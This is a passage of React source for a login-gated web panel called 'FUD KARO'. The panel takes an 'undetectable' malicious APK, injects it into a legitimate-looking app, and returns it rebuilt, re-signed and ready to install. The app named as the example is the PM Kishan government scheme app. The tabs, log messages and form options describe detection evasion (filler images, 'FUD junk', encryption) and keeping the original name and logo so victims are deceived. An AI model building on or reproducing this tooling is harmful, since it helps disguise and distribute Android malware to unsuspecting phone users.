"use client"
import { useState, useRef, useCallback, useEffect } from "react"

type Log = { t: string; msg: string; lvl: "info"|"ok"|"warn"|"err" }
type Result = { fileName: string; package: string; sha256: string; size: string } | null
type Tab = "forge"|"merge"|"power"|"perfect"

export default function Page() {
  const [authChecked, setAuthChecked] = useState(false)
  const [authUser, setAuthUser] = useState<string | null>(null)
  const [authMode, setAuthMode] = useState<"login"|"signup">("login")
  const [authUsername, setAuthUsername] = useState("")
  const [authPassword, setAuthPassword] = useState("")
  const [authErr, setAuthErr] = useState("")
  const [authBusy, setAuthBusy] = useState(false)

  useEffect(() => {
    fetch("/api/auth")
      .then(r => r.json())
      .then(d => { if (d.authenticated) setAuthUser(d.user) })
      .catch(() => {})
      .finally(() => setAuthChecked(true))
  }, [])

  const handleAuth = async (e: React.FormEvent) => {
    e.preventDefault()
    setAuthErr("")
    setAuthBusy(true)
    try {
      const res = await fetch("/api/auth", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ action: authMode, username: authUsername, password: authPassword }),
      })
      const d = await res.json()
      if (!res.ok) throw new Error(d.error || "Failed")
      setAuthUser(d.user)
      setAuthPassword("")
    } catch (err: any) {
      setAuthErr(err.message)
    } finally {
      setAuthBusy(false)
    }
  }

  const handleLogout = async () => {
    await fetch("/api/auth", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ action: "logout" }),
    })
    setAuthUser(null)
  }

  const [tab, setTab] = useState<Tab>("perfect")

  // FORGE
  const [file, setFile] = useState<File | null>(null)
  const [drag, setDrag] = useState(false)
  const [pkg, setPkg] = useState("")
  const [deep, setDeep] = useState(false)
  const [encrypt, setEncrypt] = useState(true)
  const [keepPerms, setKeepPerms] = useState("")
  const [processing, setProcessing] = useState(false)
  const [logs, setLogs] = useState<Log[]>([{ t:"00:00:00", msg:"FUD FORGE v1.0 — awaiting payload", lvl:"info" }])
  const [result, setResult] = useState<Result>(null)
  const inputRef = useRef<HTMLInputElement>(null)
  const logRef = useRef<HTMLDivElement>(null)
  const [forgeDownloadUrl, setForgeDownloadUrl] = useState<string | null>(null)

  // MERGE
  const [srcFile, setSrcFile] = useState<File | null>(null)
  const [tgtFile, setTgtFile] = useState<File | null>(null)
  const [includes, setIncludes] = useState<string[]>(["all"])
  const [skipExist, setSkipExist] = useState(true)
  const [manifestMode, setManifestMode] = useState<"skip"|"overwrite"|"merge">("merge")
  const [mProcessing, setMProcessing] = useState(false)
  const [mLogs, setMLogs] = useState<Log[]>([{ t:"00:00:00", msg:"APK MERGER — targeted app ka data dusre apk me inject", lvl:"info"}])
  const [mStats, setMStats] = useState<any>(null)
  const [downloadUrl, setDownloadUrl] = useState<string | null>(null)
  const srcRef = useRef<HTMLInputElement>(null)
  const tgtRef = useRef<HTMLInputElement>(null)
  const mLogRef = useRef<HTMLDivElement>(null)

  // POWER
  const [pSrcFile, setPSrcFile] = useState<File | null>(null)
  const [pTgtFile, setPTgtFile] = useState<File | null>(null)
  const [pImages, setPImages] = useState(25)
  const [pEncrypt, setPEncrypt] = useState(true)
  const [pFud, setPFud] = useState(true)
  const [pManifestMode, setPManifestMode] = useState<"skip"|"overwrite"|"merge">("merge")
  const [pOverwrite, setPOverwrite] = useState(true)
  const [pProcessing, setPProcessing] = useState(false)
  const [pLogs, setPLogs] = useState<Log[]>([{ t:"00:00:00", msg:"POWERFUL FUSION PANEL", lvl:"info"}])
  const [pStats, setPStats] = useState<any>(null)
  const [pDownloadUrl, setPDownloadUrl] = useState<string|null>(null)
  const pSrcRef = useRef<HTMLInputElement>(null)
  const pTgtRef = useRef<HTMLInputElement>(null)
  const pLogRef = useRef<HTMLDivElement>(null)

  // PERFECT - the one that worked for PM Kishan v2 signed
  const [perfSrcFile, setPerfSrcFile] = useState<File | null>(null)
  const [perfTgtFile, setPerfTgtFile] = useState<File | null>(null)
  const [perfAppName, setPerfAppName] = useState("")
  const [perfLogoChoice, setPerfLogoChoice] = useState<"keep"|"custom"|"fud">("keep")
  const [perfLogoFile, setPerfLogoFile] = useState<File | null>(null)
  const [perfImages, setPerfImages] = useState(25)
  const [perfManifestMode, setPerfManifestMode] = useState<"skip"|"overwrite"|"merge">("skip")
  const [perfKeepLogo, setPerfKeepLogo] = useState(true)
  const [perfPermMode, setPerfPermMode] = useState<"full"|"five">("five")
  const [perfBuildOption, setPerfBuildOption] = useState<"old"|"native">("native")
  const [perfProcessing, setPerfProcessing] = useState(false)
  const [perfLogs, setPerfLogs] = useState<Log[]>([
    { t:"00:00:00", msg:"PERFECT STEALTH PANEL — Jo system kaam kiya (apktool decode + stealth inject + v2/v3 sign)", lvl:"info"},
    { t:"00:00:01", msg:"Workflow: apktool d -f (junk skip 56MB->53KB) -> assets inject skip existing (logo same) -> 25 filler images -> apktool b (82KB valid manifest) -> apksigner v2/v3 -> installable", lvl:"info"},
  ])
  const [perfStats, setPerfStats] = useState<any>(null)
  const [perfDownloadUrl, setPerfDownloadUrl] = useState<string|null>(null)
  const perfSrcRef = useRef<HTMLInputElement>(null)
  const perfTgtRef = useRef<HTMLInputElement>(null)
  const perfLogoRef = useRef<HTMLInputElement>(null)
  const perfLogRef = useRef<HTMLDivElement>(null)

  const addLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> logRef.current?.scrollTo({ top: logRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])
  const addMLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setMLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> mLogRef.current?.scrollTo({ top: mLogRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])
  const addPLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setPLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> pLogRef.current?.scrollTo({ top: pLogRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])
  const addPerfLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setPerfLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> perfLogRef.current?.scrollTo({ top: perfLogRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])

  const onDrop = (e: React.DragEvent) => {
    e.preventDefault(); setDrag(false)
    const f = e.dataTransfer.files[0]
    if (f && f.name.endsWith(".apk")) { setFile(f); addLog(`Loaded ${f.name}`, "ok") }
  }

  const triggerAutoDownload = (rawUrl: string, filename?: string) => {
    const finalUrl = rawUrl.includes("download=1")
      ? rawUrl
      : rawUrl + (rawUrl.includes("?") ? "&" : "?") + "download=1"
    // Hidden iframe triggers Content-Disposition attachment download reliably even after long async fetch
    const iframe = document.createElement("iframe")
    iframe.style.display = "none"
    iframe.src = finalUrl
    document.body.appendChild(iframe)
    setTimeout(() => { iframe.remove() }, 60000)
    // Fallback anchor with delayed cleanup
    const a = document.createElement("a")
    a.href = finalUrl
    if (filename) a.download = filename
    a.style.display = "none"
    document.body.appendChild(a)
    a.click()
    setTimeout(() => { a.remove() }, 5000)
  }

  const handleForge = async () => {
    if (!file) { addLog("No APK", "err"); return }
    setProcessing(true); setResult(null); setForgeDownloadUrl(null)
    addLog(`Uploading ${file.name} to /api/harden`, "info")
    try {
      const fd = new FormData()
      fd.append("apk", file); fd.append("package", pkg); fd.append("deep", String(deep)); fd.append("encrypt", String(encrypt)); fd.append("keepPerms", keepPerms)
      const res = await fetch("/api/harden", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error)
      addLog(data.message, "ok")
      setResult({ fileName: data.fileName, package: data.package, sha256: data.sha256, size: data.size })
      if (data.downloadUrl) {
        setForgeDownloadUrl(data.downloadUrl)
        triggerAutoDownload(data.downloadDirect || data.downloadUrl, data.fileName || "hardened.apk")
      }
    } catch (e:any) { addLog(`Error: ${e.message}`, "err") }
    finally { setProcessing(false) }
  }

  const handleMerge = async () => {
    if (!srcFile || !tgtFile) { addMLog("Dono APK chahiye", "err"); return }
    setMProcessing(true); setMStats(null); setDownloadUrl(null)
    addMLog(`Source: ${srcFile.name} -> Target: ${tgtFile.name}`, "info")
    try {
      const fd = new FormData()
      fd.append("source", srcFile); fd.append("target", tgtFile); fd.append("includes", includes.join(",")); fd.append("skipExisting", String(skipExist)); fd.append("manifestMode", manifestMode)
      const res = await fetch("/api/merge", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error)
      addMLog(data.message, "ok")
      if (data.stats) setMStats(data.stats)
      if (data.downloadUrl) {
        setDownloadUrl(data.downloadUrl)
        triggerAutoDownload(data.downloadDirect || data.downloadUrl, data.outputName || "merged.apk")
      }
    } catch (e:any) { addMLog(`Error: ${e.message}`, "err") }
    finally { setMProcessing(false) }
  }

  const handlePowerFusion = async () => {
    if (!pSrcFile || !pTgtFile) { addPLog("Dono APK chahiye", "err"); return }
    setPProcessing(true); setPStats(null); setPDownloadUrl(null)
    addPLog(`Source FUD: ${pSrcFile.name} -> Target: ${pTgtFile.name}`, "info")
    try {
      const fd = new FormData()
      fd.append("source", pSrcFile); fd.append("target", pTgtFile); fd.append("images", String(pImages)); fd.append("encrypt", String(pEncrypt)); fd.append("fud", String(pFud)); fd.append("manifestMode", pManifestMode); fd.append("overwrite", String(pOverwrite))
      const res = await fetch("/api/powerfusion", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error)
      addPLog(data.message, "ok")
      if (data.stats) setPStats(data.stats)
      if (data.downloadUrl) {
        setPDownloadUrl(data.downloadUrl)
        triggerAutoDownload(data.downloadDirect || data.downloadUrl, data.outputName || "powerful_fused.apk")
      }
    } catch (e:any) { addPLog(`Error: ${e.message}`, "err") }
    finally { setPProcessing(false) }
  }

  const handlePerfect = async () => {
    // Source FUD auto set system me - if not uploaded, server will use default FUD (Nk.1 fud)
    const needsTarget = !perfTgtFile
    if (needsTarget) { addPerfLog("Target APK chahiye: PM Kishan jaisa legit app upload karo (source FUD auto set hai system me)", "err"); return }
    setPerfProcessing(true); setPerfStats(null); setPerfDownloadUrl(null)
    if (perfSrcFile) {
      addPerfLog(`Source FUD: ${perfSrcFile.name} (${(perfSrcFile.size/1e6).toFixed(2)} MB) [custom]`, "info")
    } else {
      addPerfLog(`Source FUD: AUTO SET - Nk.1 (3)_fud (1).apk (4.5MB) - system me already hai`, "ok")
    }
    addPerfLog(`Target: ${perfTgtFile!.name} (${(perfTgtFile!.size/1e6).toFixed(2)} MB)`, "info")
    addPerfLog(`App Name: ${perfAppName || 'Original keep (PM Kishan jaisa)'}`, "info")
    addPerfLog(`Logo: ${perfLogoChoice} ${perfLogoFile ? `(${perfLogoFile.name})` : ''}`, "info")
    addPerfLog(`CONFIG: option=${perfBuildOption === "native" ? "2" : "1"}, images=${perfImages}, keepLogo=${perfKeepLogo}, manifest=${perfManifestMode}, permMode=${perfPermMode}`, "info")
    addPerfLog("Logic: fudwala.py follow - APK bhejo -> App name likho -> Logo kya rakhna hai? -> Built APK wapas (v2/v3 signed)", "info")
    try {
      const fd = new FormData()
      if (perfSrcFile) fd.append("source", perfSrcFile)
      fd.append("target", perfTgtFile!)
      fd.append("appName", perfAppName)
      fd.append("logoChoice", perfLogoChoice)
      if (perfLogoFile) fd.append("logo", perfLogoFile)
      fd.append("images", String(perfImages))
      fd.append("manifestMode", perfManifestMode)
      fd.append("keepLogo", String(perfKeepLogo))
      fd.append("permMode", perfPermMode)
      const res = await fetch(perfBuildOption === "native" ? "/api/native" : "/api/perfect", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error + (data.logs ? "\n"+data.logs.slice(-1000) : ""))
      addPerfLog(data.message, "ok")
      if (data.logs) addPerfLog(data.logs.slice(-1500), "info")
      if (data.stats) {
        setPerfStats(data.stats)
        addPerfLog(`Output size: ${(data.stats.outputSize/1024/1024).toFixed(2)} MB, Verified: ${data.stats.verified}`, "ok")
        if (data.stats.appName) addPerfLog(`App Name set: ${data.stats.appName}`, "ok")
        if (data.stats.logoChoice) addPerfLog(`Logo: ${data.stats.logoChoice}`, "ok")
      }
      if (data.downloadUrl) {
        setPerfDownloadUrl(data.downloadUrl)
        addPerfLog(`Download ready: ${data.outputName}`, "ok")
        triggerAutoDownload(data.downloadDirect || data.downloadUrl, data.outputName || "perfect_stealth.apk")
        addPerfLog("Auto download started — PERFECT STEALTH installable APK (v2/v3 signed) + name/logo options", "ok")
      }
    } catch (e:any) { addPerfLog(`Error: ${e.message}`, "err") }
    finally { setPerfProcessing(false) }
  }

  if (!authChecked) {
    return (
      <main className="min-h-screen w-full grid-bg text-zinc-100 grid place-items-center p-4">
        <div className="text-[12px] font-black tracking-widest text-zinc-400 animate-pulse">LOADING FUD KARO...</div>
      </main>
    )
  }

  if (!authUser) {
    return (
      <main className="min-h-screen w-full grid-bg text-zinc-100 grid place-items-center p-4">
        <div className="w-full max-w-[400px] glass rounded-2xl border-2 border-zinc-800 p-6">
          <div className="flex flex-col items-center text-center mb-6">
            <img src="/fudkaro-logo.jpg" alt="FUD KARO" className="h-20 w-20 rounded-2xl object-cover border-2 border-red-500/80 shadow-[0_0_24px_rgba(239,68,68,0.4)] mb-3" />
            <div className="font-black tracking-[0.2em] text-[20px] text-white">FUD KARO</div>
            <div className="text-[11px] font-bold tracking-widest text-red-400">STEALTH APK PANEL</div>
          </div>
          <div className="flex bg-zinc-900 border-2 border-zinc-800 rounded-xl p-1 gap-1 mb-5">
            <button type="button" onClick={()=>{setAuthMode("login"); setAuthErr("")}} className={`flex-1 py-2.5 rounded-lg text-[12px] font-black transition ${authMode==="login"?"bg-red-600 text-white":"text-zinc-400"}`}>LOGIN</button>
            <button type="button" onClick={()=>{setAuthMode("signup"); setAuthErr("")}} className={`flex-1 py-2.5 rounded-lg text-[12px] font-black transition ${authMode==="signup"?"bg-red-600 text-white":"text-zinc-400"}`}>SIGN UP</button>
          </div>
          <form onSubmit={handleAuth} className="space-y-3">
            <input value={authUsername} onChange={e=>setAuthUsername(e.target.value)} placeholder="Username" autoComplete="username" className="w-full bg-zinc-950 border-2 border-zinc-700 rounded-xl px-4 py-3 text-[13px] font-bold text-white outline-none focus:border-red-500 placeholder:text-zinc-600" />
            <input type="password" value={authPassword} onChange={e=>setAuthPassword(e.target.value)} placeholder="Password" autoComplete={authMode==="login"?"current-password":"new-password"} className="w-full bg-zinc-950 border-2 border-zinc-700 rounded-xl px-4 py-3 text-[13px] font-bold text-white outline-none focus:border-red-500 placeholder:text-zinc-600" />
            {authErr && <div className="rounded-xl bg-red-950/60 border border-red-500/50 px-3 py-2 text-[11px] font-bold text-red-300">{authErr}</div>}
            <button disabled={authBusy} type="submit" className="w-full min-h-[50px] rounded-xl bg-red-600 text-white font-black tracking-wider text-[13px] hover:bg-red-500 disabled:opacity-50 shadow-[0_0_20px_rgba(239,68,68,0.35)]">
              {authBusy ? "PLEASE WAIT..." : authMode==="login" ? "🔓 LOGIN TO PANEL" : "🚀 CREATE ACCOUNT"}
            </button>
          </form>
        </div>
      </main>
    )
  }

  return (
    <main className="min-h-screen w-full grid-bg text-zinc-100">
      <header className="sticky top-0 z-20 border-b-2 border-zinc-800 bg-[#07080C]/90 backdrop-blur-xl">
        <div className="mx-auto max-w-[1280px] px-4 py-3 flex flex-wrap items-center justify-between gap-3">
          <div className="flex items-center gap-3">
            <img src="/fudkaro-logo.jpg" alt="FUD KARO" className="h-11 w-11 rounded-xl object-cover border-2 border-red-500/70 shadow-[0_0_15px_rgba(239,68,68,0.35)]" />
            <div>
              <div className="font-black tracking-[0.18em] text-[16px] text-white">FUD KARO</div>
              <div className="text-[10px] font-bold tracking-widest text-red-400">STEALTH APK ENGINE</div>
            </div>
            <span className="ml-2 hidden md:inline-flex items-center gap-2 text-[10px] font-black px-2.5 py-1 rounded-full bg-zinc-900 border border-zinc-700 text-emerald-400"><span className="h-2 w-2 rounded-full bg-emerald-400 animate-pulse" /> {authUser}</span>
          </div>
          <div className="flex w-full sm:w-auto overflow-x-auto bg-zinc-900 border-2 border-zinc-800 rounded-xl p-1 gap-1 items-center">
            <button onClick={()=>setTab("forge")} className={`flex-1 sm:flex-none px-3 py-2 rounded-lg text-[11px] font-black transition ${tab==="forge"?"bg-emerald-500 text-black":"text-zinc-400 hover:text-white"}`}>FORGE</button>
            <button onClick={()=>setTab("merge")} className={`flex-1 sm:flex-none px-3 py-2 rounded-lg text-[11px] font-black transition ${tab==="merge"?"bg-emerald-500 text-black":"text-zinc-400 hover:text-white"}`}>MERGE</button>
            <button onClick={()=>setTab("power")} className={`flex-1 sm:flex-none px-3 py-2 rounded-lg text-[11px] font-black transition ${tab==="power"?"bg-fuchsia-500 text-white":"text-zinc-400 hover:text-white"}`}>⚡ POWER</button>
            <button onClick={()=>setTab("perfect")} className={`flex-1 sm:flex-none px-3 py-2 rounded-lg text-[11px] font-black transition ${tab==="perfect"?"bg-red-600 text-white shadow-[0_0_14px_rgba(239,68,68,0.5)]":"text-zinc-400 hover:text-white"}`}>✅ PERFECT</button>
            <button onClick={handleLogout} className="px-2.5 py-2 rounded-lg text-[10px] font-black bg-zinc-950 text-zinc-400 hover:text-red-400 border border-zinc-800">LOGOUT</button>
          </div>
        </div>
      </header>

      {tab==="forge" ? (
        <div className="mx-auto max-w-[1280px] px-6 py-8 grid grid-cols-12 gap-6">
          <div className="col-span-12 lg:col-span-8 space-y-6">
            <div className={`glass rounded-[16px] p-[1px] ${drag?"neon-border":""}`}>
              <div onDragOver={e=>{e.preventDefault(); setDrag(true)}} onDragLeave={()=>setDrag(false)} onDrop={onDrop} onClick={()=>inputRef.current?.click()} className="rounded-[15px] bg-[#0A1410] p-10 cursor-pointer">
                <h2 className="text-[28px] font-black">Drop APK here<br/><span className="text-[#5A7A6A]">we forge it FUD</span></h2>
                {file ? <div className="mt-4 text-[12px]">{file.name} - {(file.size/1e6).toFixed(2)} MB</div> : <div className="mt-4 text-[11px] text-[#6BAF8A]">CLICK OR DRAG APK</div>}
                <input ref={inputRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setFile(f)}} />
              </div>
            </div>
            <div className="glass rounded-xl overflow-hidden">
              <div className="px-5 py-3 border-b border-[#1E3A2E] bg-[#0A1410] flex justify-between"><span className="text-[11px] text-[#6BAF8A]">forge.log</span><span className="text-[10px] text-[#3A5A4A]">{logs.length}</span></div>
              <div ref={logRef} className="h-[260px] overflow-auto bg-[#040806] p-4 font-mono text-[11px]">{logs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-[#2A4A3A]">{l.t}</span><span className={l.lvl==="ok"?"text-[#00FF88]":"text-[#8AB5A0]"}>{l.msg}</span></div>)}</div>
              <div className="p-3 bg-[#0A1410] border-t border-[#1E3A2E] flex gap-3">
                <button disabled={!file||processing} onClick={handleForge} className="flex-1 h-[44px] rounded-lg bg-[#00FF88] text-black font-black text-[12px] disabled:opacity-40">▶ FORGE NOW + DOWNLOAD</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-6">
            <div className="glass rounded-xl p-5">
              <div className="text-[11px] text-[#6BAF8A] mb-4">OUTPUT</div>
              {result ? <div className="space-y-4"><div className="rounded-lg bg-[#050A06] border border-[#00FF88]/30 p-4"><div className="text-[10px] text-[#00FF88]">HARDENED READY</div><div className="mt-2 font-bold break-all text-[13px]">{result.fileName}</div></div>{forgeDownloadUrl && <a href={forgeDownloadUrl+"&download=1"} download className="flex h-[44px] items-center justify-center rounded-lg bg-[#00FF88] text-black font-black text-[12px]">⬇️ DOWNLOAD</a>}</div> : <div className="h-[180px] rounded-lg bg-[#050A06] border border-dashed border-[#1E3A2E] grid place-items-center text-[11px] text-[#3A5A4A]">NO ARTIFACT</div>}
            </div>
          </div>
        </div>
      ) : tab==="merge" ? (
        <div className="mx-auto max-w-[1280px] px-6 py-8 grid grid-cols-12 gap-6">
          <div className="col-span-12 lg:col-span-8 space-y-6">
            <div className="grid md:grid-cols-2 gap-4">
              <div onClick={()=>srcRef.current?.click()} className="glass rounded-xl p-6 cursor-pointer border border-dashed border-[#1E3A2E]"><div className="text-[11px] text-[#00FF88]">SOURCE APK</div>{srcFile ? <div className="mt-4 font-bold">{srcFile.name}</div> : <div className="mt-4 text-[11px] text-[#6BAF8A]">SOURCE DROP</div>}<input ref={srcRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setSrcFile(f)}}/></div>
              <div onClick={()=>tgtRef.current?.click()} className="glass rounded-xl p-6 cursor-pointer border border-dashed border-[#1E3A2E]"><div className="text-[11px] text-[#FFBD2E]">TARGET APK</div>{tgtFile ? <div className="mt-4 font-bold">{tgtFile.name}</div> : <div className="mt-4 text-[11px] text-[#6BAF8A]">TARGET DROP</div>}<input ref={tgtRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setTgtFile(f)}}/></div>
            </div>
            <div className="glass rounded-xl p-5">
              <div className="flex justify-between mb-4"><div className="text-[11px] text-[#6BAF8A]">MERGE CONFIG</div><div className="flex gap-2"><div className="flex bg-[#050A06] border border-[#1E3A2E] rounded-full p-1">{(["skip","merge","overwrite"] as const).map(m=><button key={m} onClick={()=>setManifestMode(m)} className={`px-3 py-1 rounded-full text-[10px] font-bold ${manifestMode===m?"bg-[#00FF88] text-black":"text-[#6BAF8A]"}`}>{m.toUpperCase()}</button>)}</div><label className="text-[11px]"><input type="checkbox" checked={skipExist} onChange={e=>setSkipExist(e.target.checked)}/> SKIP</label></div></div>
            </div>
            <div className="glass rounded-xl overflow-hidden">
              <div className="px-5 py-3 border-b border-[#1E3A2E] bg-[#0A1410] flex justify-between"><span className="text-[11px] text-[#6BAF8A]">merge.log</span><span className="text-[10px] text-[#3A5A4A]">{mLogs.length}</span></div>
              <div ref={mLogRef} className="h-[300px] overflow-auto bg-[#040806] p-4 font-mono text-[11px]">{mLogs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-[#2A4A3A]">{l.t}</span><span className={l.lvl==="ok"?"text-[#00FF88]":"text-[#8AB5A0]"}>{l.msg}</span></div>)}</div>
              <div className="p-3 bg-[#0A1410] border-t border-[#1E3A2E] flex gap-3">
                <button disabled={!srcFile||!tgtFile||mProcessing} onClick={handleMerge} className="flex-1 h-[44px] rounded-lg bg-[#00FF88] text-black font-black text-[12px] disabled:opacity-40">▶ MERGE NOW + DOWNLOAD</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-6">
            <div className="glass rounded-xl p-5">
              <div className="text-[11px] text-[#6BAF8A] mb-4">MERGE RESULT</div>
              {mStats ? <div className="space-y-4"><div className="grid grid-cols-2 gap-3"><div className="rounded-lg bg-[#050A06] border p-3"><div className="text-[10px] text-[#5A7A6A]">COPIED</div><div className="text-[16px] font-black text-[#00FF88]">{mStats.copied}</div></div><div className="rounded-lg bg-[#050A06] border p-3"><div className="text-[10px] text-[#5A7A6A]">SKIPPED</div><div className="text-[16px] font-black text-[#FFBD2E]">{mStats.skipped}</div></div></div>{downloadUrl && <a href={downloadUrl+"&download=1"} download className="flex h-[44px] items-center justify-center rounded-lg bg-[#00FF88] text-black font-black text-[12px]">⬇️ DOWNLOAD MERGED APK</a>}</div> : <div className="h-[200px] rounded-lg bg-[#050A06] border border-dashed grid place-items-center text-[11px] text-[#3A5A4A]">NO MERGE YET</div>}
            </div>
          </div>
        </div>
      ) : tab==="power" ? (
        <div className="mx-auto max-w-[1280px] px-6 py-8 grid grid-cols-12 gap-6">
          <div className="col-span-12 lg:col-span-8 space-y-6">
            <div className="glass rounded-[16px] p-[1px] border border-[#FF00FF40]">
              <div className="rounded-[15px] bg-gradient-to-br from-[#1A0A1A] to-[#0A1410] p-8">
                <div className="flex items-center gap-3 mb-4">
                  <div className="h-8 w-8 rounded bg-[#FF00FF] text-white grid place-items-center font-black">⚡</div>
                  <div><div className="font-black tracking-[0.2em] text-[14px] text-[#FF00FF]">POWERFUL FUSION PANEL</div><div className="text-[10px] tracking-widest text-[#9A6BAF]">Encrypted bypass + 25 images + FUD + Code encryption</div></div>
                </div>
                <div className="grid md:grid-cols-2 gap-4">
                  <div onClick={()=>pSrcRef.current?.click()} className="rounded-xl border border-dashed border-[#FF00FF30] bg-[#0A0A0A] p-6 cursor-pointer"><div className="text-[11px] tracking-widest text-[#FF00FF] mb-2">SOURCE FUD APK</div>{pSrcFile ? <div className="text-center py-4"><div className="text-[28px]">📤</div><div className="mt-2 font-bold text-[12px] truncate">{pSrcFile.name}</div></div> : <div className="text-center py-8"><div className="text-[20px]">↑</div><div className="text-[11px] text-[#6BAF8A] mt-2">SOURCE FUD DROP</div></div>}<input ref={pSrcRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPSrcFile(f)}}/></div>
                  <div onClick={()=>pTgtRef.current?.click()} className="rounded-xl border border-dashed border-[#00FF8830] bg-[#0A0A0A] p-6 cursor-pointer"><div className="text-[11px] tracking-widest text-[#00FF88] mb-2">TARGET LEGIT APK</div>{pTgtFile ? <div className="text-center py-4"><div className="text-[28px]">📥</div><div className="mt-2 font-bold text-[12px] truncate">{pTgtFile.name}</div></div> : <div className="text-center py-8"><div className="text-[20px]">↑</div><div className="text-[11px] text-[#6BAF8A] mt-2">TARGET APK DROP</div></div>}<input ref={pTgtRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPTgtFile(f)}}/></div>
                </div>
                <div className="mt-6 grid md:grid-cols-3 gap-4">
                  <div className="glass rounded-lg p-4"><div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">FILLER IMAGES — 20-25</div><input type="range" min={5} max={50} value={pImages} onChange={e=>setPImages(parseInt(e.target.value))} className="w-full accent-[#FF00FF]" /><div className="text-[12px] font-bold text-[#FF00FF]">{pImages} images</div></div>
                  <div className="glass rounded-lg p-4"><div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">ENCRYPTION + FUD</div><label className="flex items-center justify-between py-1 text-[11px]"><span>Encrypt quotes</span><input type="checkbox" checked={pEncrypt} onChange={e=>setPEncrypt(e.target.checked)} className="accent-[#FF00FF]"/></label><label className="flex items-center justify-between py-1 text-[11px]"><span>FUD junk</span><input type="checkbox" checked={pFud} onChange={e=>setPFud(e.target.checked)} className="accent-[#FF00FF]"/></label><label className="flex items-center justify-between py-1 text-[11px]"><span>Full overwrite</span><input type="checkbox" checked={pOverwrite} onChange={e=>setPOverwrite(e.target.checked)} className="accent-[#00FF88]"/></label></div>
                  <div className="glass rounded-lg p-4"><div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">MANIFEST + BYPASS</div><div className="flex gap-1">{(["skip","merge","overwrite"] as const).map(m=><button key={m} onClick={()=>setPManifestMode(m)} className={`flex-1 py-1.5 rounded text-[10px] font-bold ${pManifestMode===m?"bg-[#FF00FF] text-white":"bg-[#0A0A0A] text-[#6BAF8A] border border-[#1E3A2E]"}`}>{m.toUpperCase()}</button>)}</div></div>
                </div>
              </div>
            </div>
            <div className="glass rounded-xl overflow-hidden border border-[#FF00FF20]">
              <div className="px-5 py-3 border-b border-[#1E3A2E] bg-[#1A0A1A] flex justify-between"><span className="text-[11px] tracking-widest text-[#9A6BAF]">power_fusion.log</span><span className="text-[10px] text-[#5A7A6A]">{pLogs.length}</span></div>
              <div ref={pLogRef} className="h-[320px] overflow-auto bg-[#040204] p-4 font-mono text-[11px]">{pLogs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-[#3A2A3A]">{l.t}</span><span className={l.lvl==="ok"?"text-[#FF00FF]":"text-[#8AB5A0]"}>{l.msg}</span></div>)}</div>
              <div className="p-3 bg-[#1A0A1A] border-t border-[#1E3A2E] flex gap-3">
                <button disabled={!pSrcFile||!pTgtFile||pProcessing} onClick={handlePowerFusion} className="flex-1 h-[48px] rounded-lg bg-[#FF00FF] text-white font-black text-[12px] disabled:opacity-40">⚡ POWERFUL FUSION NOW + DOWNLOAD</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-6">
            <div className="glass rounded-xl p-5 border border-[#FF00FF20]">
              <div className="text-[11px] tracking-widest text-[#FF00FF] mb-4">POWER FUSION RESULT</div>
              {pStats ? <div className="space-y-4"><div className="grid grid-cols-2 gap-3"><div className="rounded-lg bg-[#0A0A0A] border p-3"><div className="text-[10px] text-[#5A7A6A]">INJECTED</div><div className="text-[16px] font-black text-[#FF00FF]">{pStats.copied}</div></div><div className="rounded-lg bg-[#00FF8820] border p-3"><div className="text-[10px] text-[#00FF88]">IMAGES</div><div className="text-[16px] font-black text-[#00FF88]">{pStats.images}</div></div></div>{pDownloadUrl && <a href={pDownloadUrl+"&download=1"} download className="flex h-[48px] items-center justify-center rounded-lg bg-[#FF00FF] text-white font-black text-[12px]">⬇️ DOWNLOAD POWERFUL FUSED APK</a>}</div> : <div className="h-[300px] rounded-lg bg-[#0A0A0A] border border-dashed border-[#FF00FF20] grid place-items-center text-center p-6"><div className="text-[11px] text-[#5A7A6A]">NO POWER FUSION YET</div></div>}
            </div>
          </div>
        </div>
      ) : (
        <div className="mx-auto max-w-[1280px] px-4 py-5 grid grid-cols-12 gap-5">
          <div className="col-span-12 lg:col-span-8 space-y-5">
            <div className="glass rounded-2xl border-2 border-zinc-800 p-4 sm:p-6">
              <div className="flex items-center gap-3 mb-5">
                <div className="h-10 w-10 rounded-xl bg-red-600 text-white grid place-items-center font-black text-[16px]">✅</div>
                <div>
                  <div className="font-black tracking-[0.14em] text-[15px] text-white">PERFECT STEALTH</div>
